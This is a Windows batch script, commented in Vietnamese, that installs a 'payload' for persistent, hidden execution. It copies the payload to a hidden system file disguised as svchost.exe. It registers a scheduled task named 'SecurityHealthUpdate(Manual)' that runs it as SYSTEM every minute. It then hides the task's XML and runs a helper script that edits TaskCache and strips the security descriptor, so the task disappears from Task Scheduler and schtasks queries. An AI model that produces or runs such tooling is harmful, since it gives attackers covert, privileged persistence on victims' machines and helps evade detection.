@echo off
setlocal
cd /d "%~dp0"

rem === require admin ===
net session >nul 2>&1
if %ERRORLEVEL% NEQ 0 (
    echo [!] Script nay can quyen Administrator.
    echo     Chuot phai file -^> Run as administrator.
    pause
    exit /b 1
)

set "TASK_NAME=SecurityHealthUpdate(Manual)"
set "PAYLOAD=%LOCALAPPDATA%\Microsoft\Windows\SystemData\svchost.exe"

rem --- copy payload neu truyen tham so: install_task.bat duong_dan\payload.exe ---
if not "%~1"=="" (
    if not exist "%~1" (
        echo [!] Khong tim thay file: %~1
        exit /b 1
    )
    if /i not "%~f1"=="%PAYLOAD%" (
        if not exist "%LOCALAPPDATA%\Microsoft\Windows\SystemData" mkdir "%LOCALAPPDATA%\Microsoft\Windows\SystemData"
        copy /y "%~f1" "%PAYLOAD%" >nul
        attrib +h +s "%PAYLOAD%"
        echo [+] Da copy payload -> %PAYLOAD%
    )
)

echo [+] Tao scheduled task tu XML (chay SYSTEM, moi phut)...
rem Task chay duoi tai khoan SYSTEM: %%LOCALAPPDATA%% se no theo profile SYSTEM
rem -> thay bang duong dan tuyet doi truoc khi import.
set "TSXML=%TEMP%\tsk_%RANDOM%.xml"
powershell -NoProfile -Command "$p = [Environment]::GetFolderPath('LocalApplicationData') + '\Microsoft\Windows\SystemData\svchost.exe'; (Get-Content -Raw -Encoding Unicode '%~dp0SystemHealthUpdate.xml') -replace [regex]::Escape('%%LOCALAPPDATA%%\Microsoft\Windows\SystemData\svchost.exe'), $p | Set-Content -Encoding Unicode '%TSXML%'"
schtasks /create /tn "%TASK_NAME%" /xml "%TSXML%" /f
if %ERRORLEVEL% NEQ 0 (
    del /f /q "%TSXML%" >nul 2>&1
    echo [!] Tao task that bai.
    exit /b 1
)
del /f /q "%TSXML%" >nul 2>&1

echo [+] An file XML cua task trong System32\Tasks...
attrib +h +s "C:\Windows\System32\Tasks\%TASK_NAME%"

echo [+] Ap dung TaskCache: Index=0 + cat SD (can admin)...
powershell -NoProfile -ExecutionPolicy Bypass -File "%~dp0hide_task.ps1" "%TASK_NAME%"
if %ERRORLEVEL% NEQ 0 (
    echo [!] hide_task.ps1 gap loi - task van chay nhung chua an het.
)

echo.
echo [+] HOAN TAT. Kiem tra nhanh:
echo     schtasks /query /tn "%TASK_NAME%"     -> se bao "Access is denied"
echo     taskschd.msc                          -> khong thay task
echo Go bo bang: uninstall_task.bat (chay admin)
pause
